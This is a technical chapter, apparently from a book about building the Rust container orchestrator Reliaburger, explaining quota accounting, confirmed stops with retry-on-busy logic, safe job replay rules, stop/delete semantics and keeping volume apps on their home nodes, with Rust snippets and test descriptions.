There's a nice pay-off from making namespaces real desired state. Back when we built the scheduler, it already had a quota ledger — a per-namespace accountant that checks whether admitting an app would bust its CPU, memory, GPU, or replica budget. It was wired, tested, and completely inert, because it was fed an empty table: namespaces weren't desired state yet, so there were no budgets to enforce.

Now they are. The scheduling pass builds its ledger straight from the desired-state namespaces:

```rust
let mut quotas = crate::meat::quota::ledger_from_namespaces(&desired.namespaces);
```

Declare a namespace with `cpu = "2000m"`, apply an app that wants three replicas at 800 millicores each, and the scheduler does the arithmetic — 2,400 > 2,000 — and refuses the placement with a clear reason in the log, instead of over-committing the budget you set. A namespace with headroom admits the same app without complaint. The enforcement was built and proven long ago; all this theme did was hand it the numbers.

The arithmetic needs the right "already used", though, and for a long time it
had the wrong one. The pass charged the ledger with every *converged* app's
footprint and then admitted each unconverged app for all of its replicas. Say
`prod` has 4,000 millicores, app `a` runs three 1,000m replicas, and you scale
it to five. `a` isn't converged any more, so it wasn't charged; the quota
refused its five (0 + 5,000 > 4,000), and its three running replicas vanished
from the books. A new app `b` with two replicas then fitted into a ledger that
said 0, and `prod` ran 5,000m against its 4,000m
([#2462](https://github.com/reliaburger/reliaburger/issues/2462)). Losing a
node did the same to `max_apps`: re-placed apps weren't counted as apps.

Now the ledger is charged with every app's committed placements first, at the
footprint each was committed with, converged or not, because that's what runs.
Then an app is admitted only for what it adds: the resources it wants over
what it was committed with, and the replicas over the ones it has. A scale-up
of `a` from three to five asks for 2,000m on top of 3,000m, and a replacement
for a replica lost with its node adds nothing, so it's never refused, even in
a namespace whose quota was cut below what it already runs. The quota still
never stops something that's running; it only stops growth.

## A deploy owns what it starts

A later audit went looking for every place where a deploy said "done" before it was. There were a lot of them, and they all had the same shape: a step reported success, and something (a process, a port, a file, a route) was left with nobody responsible for it. So the rule we settled on is simple to say. A deploy *owns* everything it starts: the replacement containers, their ports, their on-disk adoption records, their routes. It keeps each of those in the supervisor until it has seen, with its own eyes, that the thing is gone. A failure never releases ownership; it just stops the deploy and leaves the leftovers where Stop or Retire can find them.

Start with the hole the stop listing above left open. Here's what the retire path uses now:

```rust
/// Preserve ownership until both force-kill and observed runtime exit succeed.
async fn kill_runtime_instance<G: Grill>(
    grill: &G,
    id: &InstanceId,
    confirmation_timeout: std::time::Duration,
) -> Result<(), BunError> {
    tokio::time::timeout(confirmation_timeout, grill.kill(id))
        .await
        .map_err(|_| BunError::StopUnconfirmed {
            instance_id: id.clone(),
            reason: "force-kill request timed out",
        })??;
    if observe_runtime_exit(grill, id, confirmation_timeout).await? {
        return Ok(());
    }
    Err(BunError::StopUnconfirmed {
        instance_id: id.clone(),
        reason: "runtime did not confirm exit after force-kill",
    })
}
```

That `??` looks like a typo, but it isn't. `tokio::time::timeout` wraps a future and gives back a `Result` of its own: `Err(Elapsed)` if time ran out, otherwise `Ok(...)` containing whatever the inner future returned, which is another `Result`. So we have `Result<Result<(), BunError>, Elapsed>`. The `map_err` turns the outer error into a `BunError`, the first `?` unwraps the timeout layer, and the second `?` unwraps `kill`'s own result. Either failure returns early. The trailing `observe_runtime_exit` asks the runtime again, because a successful signal isn't a stopped process. Rolling, blue-green, rollback and plain `relish stop` all go through this helper, so they can't drift apart again.

How long should Bun wait for the runtime? The first version hard-coded two seconds, and CI caught it out. On a busy runner `runc kill` alone took longer than that: it's a fork and exec of a Go binary that reads its state file and signals through the kernel, and every one of those steps queues behind whatever else the host is doing. A process stuck in uninterruptible I/O doesn't even die on `SIGKILL` until the I/O completes. The stop wasn't wrong, just slow, and Bun reported "stop not confirmed" and kept ownership of a container that was about to exit anyway. So the deadline is now `[runtime] stop_confirmation_timeout_secs`, read once at startup and threaded down to every stop and kill. It defaults to ten seconds, five times the budget CI outran. We didn't go higher because some of these waits run on the agent's command loop, which can spend up to two deadlines on one wedged instance (the kill request, then the exit check), and twenty seconds still sits inside the thirty-second window before a council marks a silent node's report stale. A test gives `MockGrill` a five-second kill and checks the default waits it out, while a two-second deadline still reports the stop as unconfirmed.

Slow wasn't the only way a stop could fail on a busy host ([#1898](https://github.com/reliaburger/reliaburger/issues/1898)). The process runtime asks each workload's owner process for its state, and an owner already busy with another operation answers "busy" rather than queueing the question. Under a storm of disk flushes on macOS that lasted seconds. `observe_runtime_exit` passed the answer straight up with `?`, so one "busy" failed the whole stop, though nothing about the instance was wrong. The loop now matches on the answer:

```rust
match grill.state(id).await {
    Ok(ContainerState::Stopped) => return Ok::<(), BunError>(()),
    Ok(_) | Err(crate::grill::GrillError::StateUnavailable { .. }) => {}
    Err(error) => return Err(error.into()),
}
```

`StateUnavailable` means "can't say yet", which is the same as "still running" as far as waiting goes: ask again in 100 ms. Any other error still ends the stop at once. The bound doesn't change, so a runtime that stays busy for good runs out the grace, gets the kill, and ends in `StopUnconfirmed` like any other unconfirmed stop. The `|` in a match arm accepts either pattern, and `{ .. }` ignores the variant's fields. Three tests cover it with a `MockGrill` that answers "busy" a set number of times: twice before the exit (a confirmed stop, no kill), for ever (unconfirmed within its bounds), and a different inspection failure (an error at once).

The signal itself had the same problem one step earlier ([#1902](https://github.com/reliaburger/reliaburger/issues/1902)). Sending a stop or a kill is also a request to the owner, and the request gives up after 2 s (`OWNER_REQUEST_TIMEOUT`). One fsync stall of 27 s on macOS outlasted it, and the stop failed with "process owner request timed out". We had three choices: a longer timeout, a failure for the caller to retry, or asking again inside the stop. A longer timeout only moves the cliff, and a failed stop leaves the caller to guess what happened. So the process runtime now reports a request that timed out, or found the owner busy, as `GrillError::StopUnanswered`, and the stop asks again every 100 ms:

```rust
async fn ask_until_answered<F, Fut>(within: Duration, mut send: F) -> Result<bool, BunError>
where
    F: FnMut() -> Fut,
    Fut: Future<Output = Result<(), BunError>>,
```

`send` is a closure that builds a fresh request future each time it's called. A Rust future can only be awaited once, so a retry loop takes something that makes futures, not a future. `FnMut` says the closure may be called many times; the `where` clause spells out its return type, which we can't name because every `async` block has its own anonymous type. The stop signal is asked again until the grace ends, and if the grace runs out unanswered the stop goes straight to the kill. The kill's asks share one confirmation bound between them: `send` takes the time left before the deadline, and the kill caps each ask to it.

The first version got the timing wrong, and review caught it. It started the grace when the owner finally answered, so an answer late in the grace bought the workload a second whole grace before the kill. `stop_completion_bound` (two graces for the drain and the stop, three confirmation timeouts) is what the leader sizes its own deadline from, and that stop could outrun it. Now `grace_ends` is fixed before the first ask, and the exit is awaited only for `grace_ends.saturating_duration_since(now)`. `saturating_duration_since` returns zero instead of panicking when `now` is already past the end, the way a saturating add in C clamps instead of wrapping. A grace spent entirely on asking leaves zero, and the stop goes straight to the kill.

Sending the stop signal twice is the price. The owner may have sent the first one before it stalled, and the stop signal is the app's own `stop_signal`, so a workload that treats a second one as "hurry up" will then hurry. A second `SIGKILL` changes nothing. We took that over a stop that fails while the workload is fine, and the manual says so. Five `MockGrill` tests cover it: a stop or a kill left unanswered once (asked again, confirmed) or for ever (the kill, or an unconfirmed stop, within the bound), and a stop answered late in its grace, killed within the grace plus one confirmation timeout.

An exec through a runc container's launcher had the same cliff one more time ([#2305](https://github.com/reliaburger/reliaburger/issues/2305)). Before it hands the command to the launcher's owner, the exec asks that owner whether the launcher is still running, and each ask is one owner request with the same 2 s deadline. On a test VM whose disk was busy, an ask came back "process owner request timed out" and the exec failed, though the launcher was fine. `relish exec` and an app's pre-stop hook both go this way, so a busy node turned into a failed exec or a failed hook. `ClaimedCommandExecutor::exec_role` now asks again while the failure is a lost or late answer, the same set of errors the waits for a command's end already ask again on, for up to 30 s (`EXEC_ADMISSION_TIMEOUT`). The pause starts at 10 ms and doubles up to 200 ms, and a give-up says how long it asked and how many times. Anything else, like a launcher that has exited, still refuses at once.

Where the loop lives mattered. The first version asked again inside `IntentCommands::execution`, which runs under the adapter's mutex, so a stop that wanted to seal the generation would have queued behind up to 30 s of asking. Review moved it out a level: each attempt takes the mutex afresh and drops it before it sleeps, so a seal gets in between two asks and the next ask refuses because admission is sealed. The errors arrive wrapped in an `io::Error`, so `transient_owner_error` looks inside: `get_ref()` borrows the wrapped error as a trait object, and `downcast_ref::<CommandError>()` asks whether it's really a `CommandError`, returning `None` if not, much like a checked `dynamic_cast` in C++. Unit tests pin what counts: a wrapped late answer does, and a wrapped missing record, a command that overran its own wait and a bare timeout don't. Three tests stop the launcher's owner with `SIGSTOP`. An exec started while it's stopped for 5 s returns the command's output once it's let go; before the change it failed with the VM's error. A seal started during the stall gets the mutex while the owner is still stopped, which the first version failed, and the exec doesn't run. That seal then failed on its own: its first look at the roles was a single owner request, so it left the claim for recovery. That was the stop path's version of this bug, fixed next. And an exec into a launcher that has exited refuses in well under one request deadline. A drop guard sends `SIGCONT`, so a failing test never leaves an owner stopped. Rust runs `Drop::drop` while a panic unwinds, the way a C++ destructor runs during stack unwinding, which makes it a natural place for cleanup that must happen however the test ends.

The seal had the same cliff ([#2320](https://github.com/reliaburger/reliaburger/issues/2320)). Before it retires anything, `IntentCommands::seal` checks every role's binding against its owner, and that check asks each running role's owner for its state, one 2 s request each. A stop that sealed while the owner was stalled failed on the first late answer. Worse than a failed exec, a failed seal has already taken the claim out of the executor, so the instance then needs recovery before anything can clean it up. Now `ClaimedCommandExecutor::seal` asks first. Each attempt takes the mutex, checks the roles and drops the mutex before it pauses, with the same classifier and the same 10 ms to 200 ms backoff as exec admission. The bound is the seal's own timeout, not another 30 s, less a 3 s `DRAIN_RESERVE` kept back for the drain: retiring a launcher takes one force-kill through its owner (one 2 s request), a read of its Retired record and a durable write. `tokio::time::timeout_at` wraps the whole asking and drops it at the end of its share, even halfway through a request or while it queues for the mutex. Only once the roles answer does the seal fence admission and retire them, under the guard of the attempt that answered, and the drain gets what's left. The first review caught an edge here. An owner that answered just before the deadline left the drain almost no time, so the seal failed in the drain, and that failure cost the claim. Now an answer that leaves less than the reserve gets the same timeout as no answer, with the claim untouched, and the caller can simply seal again. Nothing with side effects runs twice. Asking again is idempotent: an observation can complete the retirement record of an owner that died after its workload ended, and the next one finds it done. The seal itself runs once. The asking and the drain stay inside the timeout. The one step no deadline bounds is the durable write that fences admission before the drain, so a seal on a very slow disk can still run past its timeout. A real refusal still comes at once: an owner that died while its workload still runs isn't a late answer, so the check lets it through and the seal reports it as it always did.

Both loops now share one helper, `ask_patiently`, which takes the question as a closure: `|commands| Box::pin(commands.execution(role))` for exec admission. The closure returns a `BoxFuture<'_, io::Result<T>>`, a future on the heap whose type says it's `Send` and that it borrows the commands only for its own lifetime, while the mutex is held. `Box::pin` rather than `Box::new`, because an async block's future can hold references into itself (a local borrowed across an `.await`), so once it has been polled it mustn't move. Pinning it on the heap promises that. Since the borrow ends when that future finishes, the helper can hand back the guard with the answer, so exec admission drops it at once and the seal keeps it for the drain. We tried an async closure first (`async |commands| ...`, which chapter 18 uses). The library built, but a test that spawned the seal didn't: the compiler couldn't prove the closure's future `Send` for every lifetime the borrow might have ("implementation of `Send` is not general enough"), and a future handed to `tokio::spawn` has to be `Send`. Boxing the future and writing `Send` into its type settles it, at the price of one allocation per ask. Three tests stop or kill the owner: a seal started while it's stopped for 5 s is still waiting when it's let go and then succeeds, a seal whose owner resumes after the asking's share but before the deadline returns `TimedOut` within its timeout and keeps the claim, and a seal against an owner killed with `SIGKILL` refuses with "owner died" at once. The test from #2318 changed with it. With both an exec and a seal asking a stopped owner, the seal now succeeds once the owner resumes, and the exec never gives up asking. Which of the two gets in first is a race, so the test doesn't pin how the exec ends: it may run, refuse because admission is sealed, or be admitted and then retired by the seal.

That fixed the seal's first look, but not its second ([#2328](https://github.com/reliaburger/reliaburger/issues/2328)). Once the roles answer, `IntentCommands::seal` fences admission and starts the drain, and the drain checks every role again before it retires anything, then once more at the end to confirm they've all retired. Each check is the same one-request-per-owner ask. A host whose disk stays busy doesn't stall an owner once, the way one `SIGSTOP` does: it stalls it again a moment later, and a late answer inside the drain still failed it. That failure is the expensive kind, because by then the drain has the claim, so the instance needed recovery. The drain now asks again too, through `ask_while_late`, which shares the classifier and the 10 ms to 200 ms backoff with `ask_patiently` (both use a small `LateAnswerBackoff`) but takes no mutex and has no bound of its own. It doesn't need one: the drain already runs under the seal's guard and inside `tokio::time::timeout`, so asking again can only use the time the drain has left. Retiring a command already asked again on a lost answer, so the role checks were the last single-strike steps. A dead owner still refuses at once, since "owner died while its workload still runs" isn't a late answer. When the drain does run out of time while it's still asking, its error now carries the owner's last late answer, so a log says what it was waiting on. `ask_while_late` gets away with a plain generic closure, `FnMut() -> Fut`, where `ask_patiently` needed a `BoxFuture`. `ask_patiently` lends its closure an `&IntentCommands` borrowed from a mutex guard that lives inside the helper, so the future's type has to depend on that borrow's lifetime, and a single type parameter `Fut` can't say that. `ask_while_late`'s closure takes no argument at all. What it borrows, the drain's `&self`, its caller already holds for the whole call, so one concrete future type does. This doesn't fix every case, though. A drain whose second stall answers just before the deadline still times out and still costs the claim. The fix stops a stall from failing the drain on its first missed deadline, but it can't make time the drain doesn't have.

Testing the second stall needed a way to stall an owner after the first check had its answer but before the drain's. There's no hook between the two, but the order of the questions gives one. The check asks the launcher's owner first, then the network helper's. The test stops both owners, so the first check waits on the launcher, misses a deadline and asks again. Three seconds in, it lets the launcher's owner go. That answers the waiting ask at once, and the check moves on to the stopped helper, whose own 2 s deadline starts right then. The test takes that release as its anchor. One second later, halfway through the helper's deadline, it stops the launcher's owner again and lets the helper's go. The waiting ask answers, the seal starts its drain, and the drain's own check meets the stopped launcher. An earlier version switched at a fixed five seconds from the seal's start. Review pointed out that this left about a second of margin, counted from a point the test didn't control. Timing from a release the test causes keeps the second of margin but takes away the drift. The test also checks that the intent record says `Retiring` during the second stall, so a switch that lands in the first check fails loudly. Before the change it failed with "the seal ended during the second stall". A twin kills the launcher's owner in the same gap and requires the drain to refuse within 10 s. The stall tests run in nextest's `process-heavy` group, two at a time, so a crowded host doesn't eat that margin.

Two reads before the seal got a bounded version of the same treatment. `owned_stop` and `owned_cleanup` each ask the launcher's state before they seal, and now go through `ClaimedCommandExecutor::role_state_patiently`. The bound is where review caught our arithmetic. The first version gave them 5 s, half the agent's default 10 s stop confirmation, as if one ask were one 2 s request. It isn't. `role_state` checks every role first, one request for the launcher and one for a rootless helper, then reads the launcher again: up to 6 s. A stop then sends `runc kill`, one short command bounded at 5 s. So 5 s of patience could push a stalled stop well past the agent's 10 s. Now `RuncGrill` knows the configured `stop_confirmation_timeout_secs`, and the patience is that timeout less one worst-case ask and less the `runc kill` bound. With the default 10 s nothing is left, so the read asks once, as it did before. An operator who raises the timeout buys patience: 30 s leaves 19 s. A late answer there never cost the claim, only the stop, and the agent can stop again. When `owned_stop` finds the launcher already gone and falls through to cleanup, it hands over the state it just read, so a stalled owner isn't asked twice.

When it fails, the deploy worker emits an error instead of `Complete`, and both generations stay in ordinary supervision. The same goes for everything after the process exits. Deleting the identity directory and the adoption record returns `Result<(), BunError>` over the command channel. `()` is Rust's unit type (think `void`, but as a real value), so success carries no payload and failure explains which instance still has work outstanding. Only when both deletions succeed do we release the port and forget the instance. Rollback follows the same rule, and history tells the truth about it: `RolledBack` only when every replacement is confirmed gone, `Halted` when some old instances had already retired, `Failed` when cleanup couldn't be confirmed.

Several smaller races had the same flavour:

- **An error event isn't the end.** The worker reports an error *before* it rolls back. Releasing the app's deploy lock at that moment let a corrective deploy start while the old worker was still killing containers. Two owners, one workload. The observer now waits on the worker task's `JoinHandle` (the Tokio equivalent of joining a thread) before it writes history and releases the lock. A panicked worker is recorded as `Unknown`, whatever it said earlier.
- **Cancel is a request.** `relish cancel-deploy <id>` signals a `CancellationToken` and waits for the worker to notice. The worker checks it at safe points: health waits are read-only, so `tokio::select!` can abandon them, but a `create`, `start` or cleanup call always finishes first. The operation becomes `Cancelled` only after the worker returns. It cancels one node's attempt and doesn't touch Raft's desired state, so apply the corrected config too.
- **Tell the restart driver first.** Between our `kill` and our observing the exit, the one-second crash detector could see an instance marked `Running` exit unexpectedly and restart it. The worker now sends `BeginRetire`, which marks the instance `Stopping` and turns off retries, before it signals anything.
- **Names must not collide.** An app and a job called `web` in the same namespace both mapped to `default__web-0`, so config validation now requires distinct names. An app called `worker-g1` could collide with generation one of `worker`, so fresh deploys check every proposed ID against existing owners. After a self-upgrade, the generation counter restarts in memory, so it now starts above every adopted instance's generation, using checked arithmetic that errors instead of wrapping. Each generation also gets its own cgroup (`web/0`, `web/g7-0`): when two generations shared one, removing the old group stopped the new container as well.
- **Routes are confirmed before they're published.** The replacement's backend goes into the kernel map first; only if that works does the new map reach DNS and Wrapper. The kernel map has 32 backend slots in each node's consumer pool. The service catalogue retains every replica, so DNS and Wrapper can see replica 33 and beyond. Each node picks its bounded pool deterministically from healthy backends, preferring local ones; its stable node identity spreads remote choices across consumers. A client using the kernel map can reach that node's selected pool, rather than every replica at once. The earlier replica-33 failure was first turned into a deploy error; the bounded pool now removes that catalogue-wide limit. Ordinary stops and automatic restarts also drain in-flight requests the way a rollout does.
- **Keep the evidence cleanup needs.** Finalising a rollout rebuilds the app's local service entry: unregister it, then register it again against the council's committed allocation. If `relish stop` lands mid-rollout, the council has already withdrawn that allocation, so the second step refuses, and the first has thrown away the entry the retained replacement's cleanup needs. Bun only releases a container address once the live service map proves its backend is gone (see [Writing it down before doing it](03-talking-to-each-other.md#writing-it-down-before-doing-it)), and with no entry there's nothing to prove it against. The orchestrator retried the stop on every two-second tick, failing with "original service withdrawal is unproven" each time. It took a crash, a recovery that redeployed and a badly timed stop to hit, which is why it showed up in CI once and never in eight runs in the VM. Finalisation now keeps a `clone()` of the map from before the rebuild and puts it back if the rebuild refuses. Rust never copies heap data behind your back, so `clone()` is an explicit deep copy; for a few dozen services it's cheap, and much simpler than undoing a half-finished rebuild step by step.
- **A failed attempt mustn't leave work for the retry.** The V02 soak restarted every node and then applied its workloads. One node got the deploy for `soak-redis` before the council's allocation for it reached its view, so registering the service refused ("local service requires its committed cluster allocation"). That's fine on its own: the orchestrator retries with backoff. The trouble was what the first attempt left behind. It had already created a `Pending` instance, so the retry saw an existing owner and ran a *rollout*, for a service this node had never published. The replacement's container address was held by the runtime, but recording that hold in the discovery journal refused (the journal won't track an address for a service it has no entry for), and the agent only remembers a hold once the journal has it. Every later attempt then tried to retire that replacement and found a hold that nothing tracked, and Bun refuses to release an address it can't account for ("retained network reference requires original discovery reconciliation"). Seven attempts, then nothing. Three changes fix it. A fresh deploy whose registration fails forgets the instances it just created, as long as they never left `Pending` and the registration left no reservation behind, so the retry is another fresh deploy. A refused journal write hands the runtime's hold straight back, since a refusal decided in memory never reached disk. And retirement now asks the journal about a hold it doesn't remember. The answer is a three-variant enum, `Recorded`, `Unrecorded` or `Unknown`, rather than a `bool`, because "the journal is authoritative and says no" and "I can't tell" call for opposite actions. Launches only happen after the journal records their hold, so an unrecorded one belongs to an instance that never started and no route can name it: Bun releases it. A disabled or uncertain journal still refuses, as before.
- **Wait for the allocation instead of failing on it.** That fix made the failed attempt harmless, but it was still a failed attempt, with a five-second backoff and a scary line in the log. The 0.1.0 soak kept printing it, once right after a deploy on the same node had timed out, which made the timeout look guilty. It wasn't. The leader writes an app's placement and its catalogue allocation to the council separately, and the catalogue write can lag or be refused ("endpoint publication generation changed"), so a node's poll can say "run `web` here" while the catalogue it arrived with has no `web` in it. The reconciler now checks that before deploying: a placement whose port the catalogue doesn't allocate yet is skipped, logged once, and deployed from a later poll. It isn't a failure, so it doesn't count towards the backoff. The first version of this check broke two cluster tests: their workers run without discovery ownership, allocate services locally, and never see a catalogue, so they waited forever for an allocation they didn't need. The agent now says which kind it is in its reply to each catalogue sync (`requires_allocations` on `ConsumerUpdate`), and only an agent that registers at committed allocations makes its placements wait. The check is one `Option` method, `resolve(&service).is_none_or(|allocation| allocation.port != port)`: `is_none_or` is true for `None` and otherwise runs the closure, which also catches an allocation still at the old port after a port change. The test answers the reconciler's poll with exactly that state and failed first with the soak's own error line.
- **Replacements are recorded before they serve.** A replacement's adoption record is written before its health wait, so a bun that dies mid-rollout adopts it instead of leaking it. Replacements now run their init containers too; they used to skip them.

Most of these were found by tests that hold a runtime call open (a `kill` that doesn't return, a `create` that hangs) and then poke the agent from another direction. When every mock call returns instantly, you never see the interleavings. What they don't prove is recovery from a power cut mid-rollout; we test controlled interruption, not arbitrary crashes.

## Jobs that might already have run

Apps are easy to recover: if a web server's fate is unclear, you start it again. Jobs aren't. A job that sends invoices, migrates a schema or charges a card must not run twice just because bun crashed at an awkward moment. So every attempt ends in an outcome that's honest about what it doesn't know (from `src/bun/task_executor.rs`, trimmed):

```rust
pub enum AttemptOutcome {
    /// The process exited with this code; 0 is success.
    Exited { code: i32 },
    /// The process was killed by a signal it didn't choose.
    Signalled { signal: i32 },
    /// The attempt ran past the task timeout and was killed.
    TimedOut,
    /// Refused before its command ran: retrying can't fix the spec.
    Refused { reason: String },
    /// The runtime failed before the command ran, so a retry can't run it twice.
    LaunchFailed { reason: String },
    /// Execution may have occurred, but its exit status could not be established.
    Unknown { reason: String },
    /// The array was cancelled while the attempt ran.
    Cancelled,
}
```

The variants that carry data are little structs inside the enum, and `match` won't let you read `code` without first proving the attempt `Exited`. The distinction that matters here is between `LaunchFailed` and `Unknown`. A launch failure happened before the command was authorised to run, so retrying it is safe. Once the command was authorised, a failure to learn how it ended is `Unknown`: it might have charged the card. Unless the job sets `replay_unknown = true`, an `Unknown` or a timeout stops the run instead of retrying it. Bun never guesses "probably failed, let's retry".

The first version of this lived in the agent, as a per-job checkpoint with its own `Preparing`, `Launching` and `Unknown` phases. In 0.2.0 every job moved onto the common lifecycle of Chapter 17 and the agent stopped running jobs itself, but the rule came along unchanged.

`relish apply` refuses to start a job whose previous outcome is unknown. Our first answer was `--rerun-jobs`, the human saying "I've checked, run it again". In 0.2.0 that flag lost its recovery role. It now only mints a fresh apply operation, so jobs that already succeeded run again; a run that still has an unknown owner refuses the new admission with "acknowledge replay before another admission". The way out is `relish batch replay ID --node NODE --grant-digest DIGEST --acknowledge-side-effects`, which names the exact grant the operator checked, so an old acknowledgement can't authorise a later unknown attempt. The API accepts it only from a user with the Deployer role; GitOps, the reconciler and the service principal never can. Cron gets no exception any more either: while a definition has an unknown owner, the leader skips its occurrences, even with `overlap = "allow"`, because a new occurrence could repeat the uncertain one's side effects. Chapter 8 covers the retry budget and the crash tests behind the first version, and chapter 17 the replay that replaced it.

### One workload grant rule at both submission routes

An apply manifest and a batch request resolve their workload names and
namespaces differently, but they must ask the same authority question before
writing or dispatching. Both now call `sesame::auth::authorize_workload` after
intrinsic validation and lease checks. The helper borrows the caller and
permission map: it creates no new principal or grants. Scope, deployment and
host execution checks keep their existing order and refusal responses.

A follower still forwards the original bearer. The leader repeats the shared
rule against its authoritative grants before admitting the batch. The paired
HTTP control uses that same scoped credential for direct leader apply and
follower batch. Image workloads need deployment permission; explicit binaries
and scripts also need host-exec. Refused pairs must add no desired writes or
workload commands, and allowed pairs must reach their actual route admission.
The command acknowledgements in this authority fixture do not claim a real
process exit or container lifecycle.

## Stop means stop, delete means delete

For most of the project `relish stop web` in a cluster did two things: it deleted `web` from desired state through Raft, and it stopped the leader's own replica on the spot. Both sound reasonable. Together they made a trap. The leader's placement reconciler still had `web` recorded as converged, so when the V02 soak ran `relish stop` and then applied the same file a few seconds later, the reconciler saw the same specification come back and skipped it. The app stayed down. And there was no way at all to remove an app, short of GitOps.

Now there are two commands with two meanings. `relish stop` writes `AppStop`, which keeps the specification and puts the app in `stopped_apps`; the scheduler treats a stopped app as an override of zero replicas, and every node's reconciler retires its instances the ordinary way, the leader's included. Applying the app clears the mark. `relish delete` writes `AppDelete`, which removes it altogether. Neither reaches past a reconciler to stop a container itself, so the bookkeeping that decides what to redeploy is never out of step with what runs.

Keeping the specification had a side effect we missed. Every node's routing table gets the cluster's ingress routes from the leader, built by walking the apps in desired state, and a stopped app is still in there. So its route stayed, with no backends behind it, and the proxy answered its host with 503 instead of 404. The next soak pulse caught it: `ingress_removes_route_after_stop` waited five minutes for a 404 that never came. `cluster_ingress` now skips anything in `stopped_apps`:

```rust
desired
    .apps
    .iter()
    .filter(|(id, _)| !desired.stopped_apps.contains(*id))
```

`filter` hands the closure a reference to each `(key, value)` pair, so `id` is a `&&AppId` there; `*id` strips one layer to get the `&AppId` that `contains` wants. A stopped app keeps its service and VIP, though, with zero backends, so the same name and address come back when you apply it again.

A single Bun without a cluster got that last part wrong. There's no council there, so `relish stop` stops the replicas itself and keeps them owned, `Stopped`, for the next apply to replace. Once every exit is confirmed, the stop releases the app's service entry and ingress route, which is right for a stopped app: nothing should resolve to it. But the apply that follows sees owned replicas and takes the redeploy path, and a redeploy assumes the service it publishes backends into is already there. It wasn't, so the first replacement failed with "cannot publish backend for default/web: service not found" and the rollout rolled back to replicas that were already stopped. The fresh-deploy path registers the service; the redeploy path never had to, until stop started keeping replicas around. Now, before it rolls anything, the redeploy puts back whatever a stop released: the service, if the app has a port and the map doesn't have it, and the ingress route, if none is stored. The VIP is a hash of the app's name, so the service comes back at the address it had before, just as the cluster catalogue keeps it. Cluster mode never hit this, because there the reconciler retires the replicas outright and the next apply is a fresh deploy.

"If none is stored" was the right rule for a stopped app and a trap for a running one. While fixing the stop, we noticed that a redeploy of a running app never touched its stored route at all, beyond an insert at the very end of the rollout. Change the host and it happened to work, because that insert overwrote the entry and a final rebuild picked it up. Delete the `[app.web.ingress]` section and nothing removed anything: the old host kept routing to the new instances. The same stale entry leaked into cluster mode, where a replica node merges its own stored routes under the council's catalogue. The council dropped the route, the node's copy kept it alive. The end of the rollout (`finalise_rolling_deploy`, which blue-green shares) now makes the rolled-out spec the owner of the route, whichever way it changed:

```rust
let key = (namespace.to_string(), app_name.to_string());
match &spec.ingress {
    Some(ingress) => {
        self.ingress_configs.insert(key, ingress.clone());
    }
    None => {
        self.ingress_configs.remove(&key);
    }
}
self.rebuild_routing_table().await;
```

The pre-rollout restore still only inserts. Until the new instances are serving, the old host is the one that should answer. `redeploy_with_a_changed_ingress_host_moves_the_route` runs `a.test`, then `b.test`, then no ingress, under both rolling and blue-green, and checks that `b.test` reaches the new instances, `a.test` stops, and nothing is left at the end. Its cluster twin feeds the same three specs through a replica node alongside matching council catalogues, and a state-machine test checks the catalogue itself.

### A stopped app forgets where its data is

Keeping the specification wasn't enough, either. The V02 soak's `volume_data_survives_instance_restart` case writes a marker into a managed volume, stops the app, applies it again and reads the marker back. On one fast-tier run it got this:

```text
marker did not survive the restart: "cat: can't open '/data/marker': No such file or directory"
```

Nothing had deleted anything. A stopped app is scheduled at zero replicas, so the leader commits a scheduling decision with no placements, and that empty list replaced the only record of where the app had run. The next `apply` sent it through the scheduler like a brand-new app, and the scheduler picked whichever node scored best that second. On a different node, Bun provisioned a fresh, empty volume under the same name. The marker was still sitting on the first node. For the user, that's data loss all the same, and the manual promised the opposite: a managed volume "survives restarts and redeploys", and its snapshot recipe is stop, restore, apply.

The soak had passed this case before only by luck. It pins its own volume apps to nodes 2 and 3, so a fresh app usually landed on node 1 both times. And until the previous fix, when it didn't, the exec went to the wrong node and failed with a 404, which looked like a test bug.

The fix is one more field in desired state, `last_placed_nodes`, which the state machine fills from every decision that places something and leaves alone when a decision is empty. `relish delete` clears it. The planner consults it only when an app with a managed volume has no placement left to keep (since #3488 it does so for each missing replica: chapter 20's "The home a drain forgot" has the bug that taught us):

```rust
struct VolumeHome<'a> {
    cache: &'a mut ClusterStateCache,
    alive: &'a HashSet<NodeId>,
    unheard: &'a HashSet<NodeId>,
    dns_required: bool,
}
```

A struct that holds references needs a lifetime parameter, `'a`, which tells the compiler the struct can't outlive the cache and sets it borrows. Go would let you keep a pointer to the cache for as long as you liked. Here, `VolumeHome` is built inside one scheduling pass and gone by the end of it, and the compiler checks that. Its `reserve` method takes `self` by value, so calling it consumes the struct and releases the mutable borrow of the cache, and the rest of the pass can use the cache again.

`reserve` sorts each home node into one of three outcomes. A home that's alive, ready and still matches the app's required labels gets the replica. A home that could run it but has no room makes the app wait, because starting it elsewhere is exactly the bug. A home that's gone, or that the operator has excluded with new labels, is dropped (we've since tightened both, as you'll see below), and that replica goes through the normal scheduler: losing a local volume with its node is the documented trade-off of local storage. It checks every home before reserving any of them, so an app that ends up waiting doesn't leave phantom reservations behind for the apps after it in the same pass. Checking each home on its own wasn't enough, though (#2052): two replicas can share a home, and a node with room for one passed both checks, took both, and then refused one replica for good. `reserve` now adds up what each node is asked for as it goes, and waits when the total doesn't fit.

The gated cluster test `a_stopped_volume_app_starts_again_on_the_node_that_holds_its_volume` reproduces the soak deterministically. Three nodes carry zone labels; the app is pinned to zone `b` and lands on `v2`. Then it's stopped and applied again without the pin, so every node is empty and the scheduler, left to itself, picks `v1`, the lowest node id. Before the fix, it came back on `v1`. The new field changes the durable state format, so `compatibility::CURRENT` moved to state 44.

### "Not ready" isn't "gone"

The final-tier soak on the fixed candidate failed the same case, with the same message. This time the record of where the app ran was intact. What let us down was the line that dropped a home node that was "gone, not ready, or no longer matching the labels".

Look at how the leader decides a node isn't ready. Each node's report worker sends a state report, a capability report and a readiness report every five seconds. If the leader hasn't received anything from a node for 30 seconds, it keeps the last state report, lists the node as stale and throws away its readiness and capability evidence, so the cache it schedules against says `ready: false`. During that pulse, the report workers on nodes 2 and 3 logged `snapshot collection failed or timed out` every five seconds, for more than a minute each. The soak's own volume apps, pinned to those nodes by label, tell us exactly when: the leader logged `cannot place default/soak-redis: no eligible nodes` while node 3 was stale and `cannot place default/soak-writer` while node 2 was. The test app's re-apply landed inside node 2's window. Its home looked not ready, so it was dropped like a dead node, and the scheduler started the app on another node with a fresh, empty volume. The node had been alive the whole time, with the marker on its disk.

